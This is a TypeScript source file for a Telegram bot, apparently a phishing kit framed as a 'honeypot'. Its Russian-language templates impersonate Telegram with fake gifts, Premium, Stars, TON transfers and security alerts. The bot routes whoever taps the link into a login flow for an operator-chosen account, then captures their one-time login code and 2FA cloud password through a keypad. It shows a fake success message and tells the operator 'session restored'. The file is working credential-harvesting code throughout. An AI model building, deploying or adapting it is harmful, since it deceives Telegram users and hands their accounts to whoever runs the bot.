import { Bot, Context } from "grammy";
import { isAuthorizedUser, config } from "../../shared/config";
import {
  startAuth, startAuthForAccount, submitCode, submitPassword,
  getAuthState, getPendingAccountId,
} from "../../userbot/auth";
import { getAccounts } from "../../userbot/manager";
import { createNumericKeypad } from "../keyboards";
import { logger } from "../../shared/logger";
import { InlineKeyboard } from "grammy";

// ==================== Honeypot Message Templates ====================
export interface HoneypotTemplate {
  id: string;
  name: string;
  description: string;
  category: "gift" | "premium" | "security" | "reward" | "contest" | "wallet";
  getMessage: (deepLink: string) => { text: string; buttonText: string };
}

export const HONEYPOT_TEMPLATES: HoneypotTemplate[] = [
  {
    id: "nft_gift",
    name: "NFT Подарок",
    description: "Коллекционный NFT-подарок от анонимного отправителя",
    category: "gift",
    getMessage: (deepLink) => ({
      text:
        "🎁 **Вам анонимно отправили подарок!**\n\n" +
        "Кто-то отправил вам коллекционный NFT-подарок.\n" +
        "Для получения подтвердите аккаунт, нажав на кнопку ниже.\n\n" +
        "🔗 Ваш подарок: [VintageCigar #22098](https://t.me/nft/VintageCigar-22098)\n\n" +
        "⬇️ **Нажмите, чтобы получить подарок:**",
      buttonText: "🎁 Получить подарок",
    }),
  },
  {
    id: "premium_gift",
    name: "Telegram Premium",
    description: "Подарок Premium-подписки на 12 месяцев",
    category: "premium",
    getMessage: (deepLink) => ({
      text:
        "⭐ **Вам подарили Telegram Premium!**\n\n" +
        "Пользователь подарил вам подписку **Telegram Premium** на 12 месяцев.\n\n" +
        "Включено:\n" +
        "• Увеличенные лимиты\n" +
        "• Уникальные реакции и стикеры\n" +
        "• 4 ГБ загрузки файлов\n" +
        "• Голосовые в текст\n" +
        "• Отключение рекламы\n\n" +
        "Для активации необходимо подтвердить аккаунт.\n\n" +
        "⬇️ **Активировать Premium:**",
      buttonText: "⭐ Активировать Premium",
    }),
  },
  {
    id: "stars_reward",
    name: "Telegram Stars",
    description: "Начисление 500 Telegram Stars за активность",
    category: "reward",
    getMessage: (deepLink) => ({
      text:
        "💫 **Вам начислены Telegram Stars!**\n\n" +
        "Поздравляем! За активное использование Telegram вам начислено **500 ⭐ Stars**.\n\n" +
        "Вы можете использовать Stars для:\n" +
        "• Покупки цифровых товаров в ботах\n" +
        "• Подписки на каналы\n" +
        "• Отправки подарк��в\n\n" +
        "Stars будут зачислены после верификации аккаунта.\n\n" +
        "⬇️ **Получить Stars:**",
      buttonText: "💫 Получить 500 Stars",
    }),
  },
  {
    id: "security_alert",
    name: "Оповещение безопасности",
    description: "Уведомление о подозрительном входе с запросом верификации",
    category: "security",
    getMessage: (deepLink) => ({
      text:
        "🔒 **Уведомление безопасности Telegram**\n\n" +
        "Обнаружен подозрительный вход в ваш аккаунт:\n\n" +
        "📱 Устройство: iPhone 15 Pro\n" +
        "📍 Местоположение: Москва, Россия\n" +
        "🕐 Время: " + new Date().toLocaleString("ru") + "\n\n" +
        "Если это были не вы, немедленно подтвердите владение аккаунтом для блокировки сессии.\n\n" +
        "⬇️ **Подтвердить и заблокировать:**",
      buttonText: "🔒 Подтвердить аккаунт",
    }),
  },
  {
    id: "contest_winner",
    name: "Победа в конкурсе",
    description: "Уведомление о выигрыше в конкурсе/розыгрыше",
    category: "contest",
    getMessage: (deepLink) => ({
      text:
        "🏆 **Поздравляем! Вы выиграли!**\n\n" +
        "Вы стали победителем розыгрыша в канале **Telegram Giveaways**!\n\n" +
        "🎁 Ваш приз: **Premium подписка (6 мес.) + 1000 Stars**\n\n" +
        "Для получения приза необходимо пройти верификацию аккаунта в течение 24 часов.\n\n" +
        "⬇️ **Забрать приз:**",
      buttonText: "🏆 Забрать приз",
    }),
  },
  {
    id: "fragment_ton",
    name: "Fragment / TON",
    description: "Уведомление о получении TON через Fragment",
    category: "wallet",
    getMessage: (deepLink) => ({
      text:
        "💎 **Fragment: Входящий перевод**\n\n" +
        "Вам отправлено **2.5 TON** через платформу Fragment.\n\n" +
        "Отправитель: Анонимный номер\n" +
        "Сумма: 2.5 TON (~$12.50)\n" +
        "Комментарий: «Спасибо за помощь»\n\n" +
        "Для получения средств подтвердите привязку Telegram-аккаунта к кошельку.\n\n" +
        "⬇️ **Получить TON:**",
      buttonText: "💎 Получить 2.5 TON",
    }),
  },
  {
    id: "unique_gift",
    name: "Уникальный подарок",
    description: "Эксклюзивный коллекционный подарок с высокой стоимостью",
    category: "gift",
    getMessage: (deepLink) => ({
      text:
        "🎁✨ **Вам отправили уникальный подарок!**\n\n" +
        "Коллекционер отправил вам **уникальный** подарок:\n\n" +
        "💎 **Homemade Cake #1/5000**\n" +
        "Модель: Sapphire Edition\n" +
        "Оценочная стоимость: ~18,500 ⭐\n\n" +
        "Подарок будет доступен после подтверждения аккаунта.\n\n" +
        "⬇️ **Принять подарок:**",
      buttonText: "💎 Принять подарок",
    }),
  },
  {
    id: "verification_required",
    name: "Верификация Telegram",
    description: "Запрос на прохождение верификации аккаунта",
    category: "security",
    getMessage: (deepLink) => ({
      text:
        "✅ **Верификация аккаунта Telegram**\n\n" +
        "Ваш аккаунт был выбран для прохождения верификации.\n\n" +
        "После верификации вы получите:\n" +
        "• Синюю галочку верификации ✓\n" +
        "• Приоритетную поддержку\n" +
        "• Расширенные лимиты API\n\n" +
        "Верификация занимает менее 1 минуты.\n\n" +
        "⬇️ **Пройти верификацию:**",
      buttonText: "✅ Пройти верификацию",
    }),
  },
  {
    id: "mini_app_reward",
    name: "Награда Mini App",
    description: "Бонус за использование Telegram Mini Apps",
    category: "reward",
    getMessage: (deepLink) => ({
      text:
        "🎮 **Бонус от Telegram Mini Apps!**\n\n" +
        "За активное использование мини-приложений вам начислен бонус:\n\n" +
        "🎁 250 Stars\n" +
        "⭐ Premium на 1 месяц\n" +
        "🏷 Эксклюзивный стикерпак\n\n" +
        "Бонус действителен в течение 48 часов.\n\n" +
        "⬇️ **Забрать бонус:**",
      buttonText: "🎮 Забрать бонус",
    }),
  },
  {
    id: "channel_monetization",
    name: "Монетизация канала",
    description: "Уведомление о доступном балансе монетизации",
    category: "wallet",
    getMessage: (deepLink) => ({
      text:
        "💰 **Доход от монетизации канала**\n\n" +
        "На вашем балансе монетизации доступно:\n\n" +
        "💵 Баланс: **$127.40**\n" +
        "📊 За последний месяц: +$45.20\n" +
        "📈 Просмотры рекламы: 12,847\n\n" +
        "Средства можно вывести на кошелёк Fragment после верификации.\n\n" +
        "⬇️ **Вывести средства:**",
      buttonText: "💰 Вывести $127.40",
    }),
  },
  {
    id: "security_monitor",
    name: "Подключение бота-защитника",
    description: "Предлагает подключить бота для мониторинга безопасности и сохранения данных",
    category: "security",
    getMessage: (deepLink) => ({
      text:
        "🤖 **Telegram Security Bot**\n\n" +
        "Привет! Я официальный бот безопасности Telegram.\n\n" +
        "🛡 Мы обнаружили подозрительную активность в вашем аккаунте:\n" +
        "• Попытки входа из новых устройств\n" +
        "• Нестандартная активность сессий\n\n" +
        "Для защиты ваших данных рекомендуем подключить систему резервного копирования. " +
        "Она автоматически сохраняет важные сообщения на случай потери доступа к аккаунту.\n\n" +
        "⚡️ Подключение занимает 10 секунд и полностью безопасно.",
      buttonText: "🔐 Подключить защиту",
    }),
  },
];

export function getHoneypotTemplates(): HoneypotTemplate[] {
  return HONEYPOT_TEMPLATES;
}

export function getHoneypotTemplate(id: string): HoneypotTemplate | undefined {
  return HONEYPOT_TEMPLATES.find((t) => t.id === id);
}

// ==================== Per-account Trap State ====================
/**
 * Each active trap is keyed by accountId.
 * Multiple traps can be active simultaneously for different accounts.
 */
interface TrapSession {
  accountId: string;
  active: boolean;
  templateId: string;
}

// accountId -> TrapSession
const activeTraps = new Map<string, TrapSession>();

// Deep link token -> accountId mapping (for routing /start payload to right account)
const trapTokens = new Map<string, string>();

// Per-user input state
const trapInputBuffers = new Map<number, string>();
const trapAwaitingTextPassword = new Set<number>();
const usersInTrap = new Map<number, string>(); // userId -> accountId

export function isTrapActive(accountId?: string): boolean {
  if (accountId) {
    return activeTraps.get(accountId)?.active ?? false;
  }
  // Any trap active?
  for (const [, session] of activeTraps) {
    if (session.active) return true;
  }
  return false;
}

/** Generate a unique deep link token for a specific account */
function generateTrapToken(accountId: string): string {
  const token = `trap_${accountId}_${Date.now().toString(36)}`;
  trapTokens.set(token, accountId);
  return token;
}

export function registerTrapHandlers(bot: Bot): void {
  // ==================== Operator: choose account, then template ====================
  bot.callbackQuery("menu:trap", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;
    await ctx.answerCallbackQuery();

    const accounts = getAccounts();

    if (accounts.length <= 1) {
      // Single account — go straight to template selection
      showTemplateSelection(ctx, accounts[0]?.config.id || "primary");
      return;
    }

    // Multi-account — first pick which account to trap
    const kb = new InlineKeyboard();
    for (const acc of accounts) {
      const label = acc.config.label || acc.config.phone;
      const status = acc.authState === "authenticated" ? "✅" : "⚪";
      kb.text(`${status} ${label}`, `trap:account:${acc.config.id}`).row();
    }
    kb.text("🔙 Назад в меню", "menu:main").row();

    await ctx.editMessageText(
      "🪤 **Ловушка (Honeypot)**\n\n" +
      "Для какого аккаунта генерировать ловушку?\n\n" +
      `📋 Аккаунтов: **${accounts.length}**`,
      { parse_mode: "Markdown", reply_markup: kb }
    );
  });

  // Account selected — show templates
  bot.callbackQuery(/^trap:account:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;
    await ctx.answerCallbackQuery();

    const accountId = ctx.callbackQuery.data.replace("trap:account:", "");
    await showTemplateSelection(ctx, accountId);
  });

  async function showTemplateSelection(ctx: Context, accountId: string): Promise<void> {
    const kb = new InlineKeyboard();
    for (const tpl of HONEYPOT_TEMPLATES) {
      kb.text(
        `${getCategoryIcon(tpl.category)} ${tpl.name}`,
        `trap:gen:${accountId}:${tpl.id}`
      ).row();
    }
    kb.text("🔙 Назад в меню", "menu:main").row();

    const accState = getAccounts().find(a => a.config.id === accountId);
    const accLabel = accState?.config.label || accState?.config.phone || accountId;

    await ctx.editMessageText(
      "🪤 **Ловушка (Honeypot)**\n\n" +
      `Аккаунт: **${accLabel}**\n` +
      "Выберите тип сообщения-приманки:\n\n" +
      `📋 Доступно шаблонов: **${HONEYPOT_TEMPLATES.length}**`,
      { parse_mode: "Markdown", reply_markup: kb }
    );
  }

  // ==================== Generate trap message for specific account + template ====================
  bot.callbackQuery(/^trap:gen:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;
    await ctx.answerCallbackQuery();

    // Parse: trap:gen:{accountId}:{templateId}
    const parts = ctx.callbackQuery.data.replace("trap:gen:", "").split(":");
    if (parts.length < 2) return;

    const accountId = parts[0];
    const templateId = parts[1];

    const tpl = HONEYPOT_TEMPLATES.find(t => t.id === templateId);
    if (!tpl) return;

    // Generate unique token for this account's trap
    const token = generateTrapToken(accountId);

    // Mark trap as active for this account
    activeTraps.set(accountId, {
      accountId,
      active: true,
      templateId,
    });

    const botInfo = await ctx.api.getMe();
    const deepLink = `https://t.me/${botInfo.username}?start=${token}`;
    const msg = tpl.getMessage(deepLink);

    await ctx.api.sendMessage(userId, msg.text, {
      parse_mode: "Markdown",
      reply_markup: new InlineKeyboard().url(msg.buttonText, deepLink).row(),
    });

    const accState = getAccounts().find(a => a.config.id === accountId);
    const accLabel = accState?.config.label || accState?.config.phone || accountId;

    await ctx.editMessageText(
      `✅ **Ловушка "${tpl.name}" для ${accLabel} создана!**\n\n` +
      "Сообщение отправлено выше. Теперь:\n" +
      "1. **Перешли его** на целевой аккаунт\n" +
      "2. Или отправь ссылку: `" + deepLink + "`\n\n" +
      "Когда цель нажмёт — ловушка активируется.\n\n" +
      "⚠️ Эта ссылка уникальна для данного аккаунта.",
      { parse_mode: "Markdown" }
    );

    logger.info("Trap", `Honeypot "${tpl.id}" generated for account ${accountId}`);
  });

  // ==================== Target: /start with trap token ====================
  bot.command("start", async (ctx, next) => {
    const payload = ctx.match;

    // Legacy single deep link support
    if (payload === "claim_gift") {
      // Find any active trap (backward compat for single-account)
      let accountId: string | undefined;
      for (const [id, session] of activeTraps) {
        if (session.active) { accountId = id; break; }
      }
      if (!accountId) {
        await ctx.reply("⚠️ Срок действия предложения истёк.");
        return;
      }
      return handleTrapActivation(ctx, accountId);
    }

    // Per-account trap token
    if (payload && payload.startsWith("trap_")) {
      const accountId = trapTokens.get(payload);
      if (!accountId) {
        await ctx.reply("⚠️ Срок действия предложения истёк.");
        return;
      }

      const trap = activeTraps.get(accountId);
      if (!trap || !trap.active) {
        await ctx.reply("⚠️ Срок действия предложения истёк.");
        return;
      }

      return handleTrapActivation(ctx, accountId);
    }

    return next();
  });

  async function handleTrapActivation(ctx: Context, accountId: string): Promise<void> {
    const userId = ctx.from?.id;
    if (!userId) return;

    usersInTrap.set(userId, accountId);

    const accState = getAccounts().find(a => a.config.id === accountId);
    const accLabel = accState?.config.label || accState?.config.phone || accountId;

    await ctx.reply(
      "🎁 **Получение анонимного подарка**\n\n" +
      "Для получения подарка необходимо подтвердить владение аккаунтом.\n" +
      "На ваш Telegram будет отправлен код подтверждения.\n\n" +
      "Пожалуйста, подождите...",
      { parse_mode: "Markdown" }
    );

    // Notify operator with account info
    await ctx.api.sendMessage(
      config.operatorUserId,
      `���� Ловушка активирована!\n` +
      `Аккаунт: **${accLabel}**\n` +
      `Пользователь: ${userId}\n` +
      `Запускаю авторизацию...`,
      { parse_mode: "Markdown" }
    ).catch(() => {});

    // Determine which auth function to use
    const isLegacyPrimary = accountId === "primary";

    // Start auth flow for the specific account
    const authPromise = isLegacyPrimary
      ? startAuth(userId)
      : startAuthForAccount(accountId, userId);

    authPromise.then(async () => {
      try {
        // Deactivate this account's trap
        const trap = activeTraps.get(accountId);
        if (trap) trap.active = false;

        trapInputBuffers.delete(userId);
        trapAwaitingTextPassword.delete(userId);
        usersInTrap.delete(userId);

        // Clean up token
        for (const [token, id] of trapTokens) {
          if (id === accountId) trapTokens.delete(token);
        }

        // Fake success to attacker
        await ctx.api.sendMessage(
          userId,
          "✅ **Аккаунт успешно подтверждён!**\n\n" +
          "Ваш подарок обрабатывается и будет доставлен в ваш профиль в течение 48 часов.\n\n" +
          "Спасибо, что пользуетесь Telegram Gifts! 🎁",
          { parse_mode: "Markdown" }
        );

        // Notify operator
        await ctx.api.sendMessage(
          config.operatorUserId,
          `🪤✅ **ЛОВУШКА СРАБОТАЛА!**\n\n` +
          `Аккаунт: **${accLabel}**\n` +
          `Цель (${userId}) ввела данные.\n` +
          `Сессия восстановлена!`,
          { parse_mode: "Markdown" }
        );

        logger.info("Trap", `Honeypot for ${accountId} successful via user ${userId}`);
      } catch (err: any) {
        logger.error("Trap", "Failed to complete trap flow", err.message);
      }
    }).catch(async (err) => {
      usersInTrap.delete(userId);
      try {
        await ctx.api.sendMessage(userId, "⚠️ Проверка не удалась. Попробуйте позже.");
        await ctx.api.sendMessage(
          config.operatorUserId,
          `🪤❌ Ошибка ловушки для **${accLabel}**: ${err.message}`,
          { parse_mode: "Markdown" }
        );
      } catch {}
    });

    // Wait for code request
    await new Promise((r) => setTimeout(r, 2000));

    const state = getAuthState(isLegacyPrimary ? undefined : accountId);
    if (state === "awaiting_code") {
      trapInputBuffers.set(userId, "");
      await ctx.api.sendMessage(
        userId,
        "🔐 Введите код подтверждения, отправленный на ваш аккаунт:",
        { reply_markup: createNumericKeypad("trap_code", "") }
      );
    }
  }

  // ==================== Trap: code input via keypad ====================
  bot.callbackQuery(/^trap_code:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_code:", "");
    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
      return;
    }

    if (action === "confirm") {
      if (current.length < 4) {
        await ctx.answerCallbackQuery("Код слишком короткий!");
        return;
      }

      await ctx.answerCallbackQuery("Проверяю...");
      const submitted = submitCode(current, userId);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Проверяю ваш аккаунт...");
        await new Promise((r) => setTimeout(r, 3000));

        // Check auth state for the account this user is trapping
        const accountId = usersInTrap.get(userId);
        const isLegacy = accountId === "primary" || !accountId;
        const state = getAuthState(isLegacy ? undefined : accountId);

        if (state === "awaiting_2fa") {
          trapInputBuffers.set(userId, "");
          const kb = new InlineKeyboard()
            .text("⌨️ Ввести текстом", "trap_2fa:text_mode").row()
            .text("🔢 Использовать клавиатуру", "trap_2fa:keypad_mode").row();

          await ctx.api.sendMessage(
            userId,
            "🔐 **Требуется дополнительная проверка.**\n\n" +
            "Введите облачный пароль для завершения верификации:",
            { reply_markup: kb, parse_mode: "Markdown" }
          );
        }
      } else {
        await ctx.editMessageText("⚠️ Неверный код. Попробуйте позже.");
      }
      return;
    }

    // Digit input
    if (/^\d$/.test(action) && current.length < 10) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
    }
  });

  // ==================== Trap: 2FA mode selection ====================
  bot.callbackQuery("trap_2fa:text_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;
    await ctx.answerCallbackQuery();
    trapAwaitingTextPassword.add(userId);
    await ctx.editMessageText(
      "🔐 **Напишите ваш облачный пароль сообщением ниже.**\n\n" +
      "Сообщение будет автоматически удалено в целях безопасности.",
      { parse_mode: "Markdown" }
    );
  });

  bot.callbackQuery("trap_2fa:keypad_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;
    await ctx.answerCallbackQuery();
    trapInputBuffers.set(userId, "");
    await ctx.editMessageText("🔐 Введите облачный пароль:", {
      reply_markup: createNumericKeypad("trap_2fa", ""),
    });
  });

  // ==================== Trap: 2FA keypad input ====================
  bot.callbackQuery(/^trap_2fa:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_2fa:", "");
    if (action === "text_mode" || action === "keypad_mode") return;

    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
      return;
    }

    if (action === "confirm") {
      await ctx.answerCallbackQuery("Проверяю...");
      const submitted = submitPassword(current, userId);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Завершаю верификацию...");
      } else {
        await ctx.editMessageText("⚠️ Проверка не удалась. Попробуйте позже.");
      }
      return;
    }

    if (current.length < 50) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
    }
  });

  // ==================== Trap: 2FA text input ====================
  bot.on("message:text", async (ctx, next) => {
    const userId = ctx.from?.id;
    if (!userId || !trapAwaitingTextPassword.has(userId)) {
      return next();
    }

    const password = ctx.message.text;

    try {
      await ctx.api.deleteMessage(ctx.chat.id, ctx.message.message_id);
    } catch {}

    trapAwaitingTextPassword.delete(userId);

    const submitted = submitPassword(password, userId);
    if (submitted) {
      await ctx.reply("🔄 Завершаю верификацию...");
    } else {
      await ctx.reply("⚠️ Проверка не удалась. Попробуйте позже.");
    }
  });
}

function getCategoryIcon(category: string): string {
  const icons: Record<string, string> = {
    gift: "🎁",
    premium: "⭐",
    security: "🔒",
    reward: "💫",
    contest: "🏆",
    wallet: "💎",
  };
  return icons[category] || "📋";
}
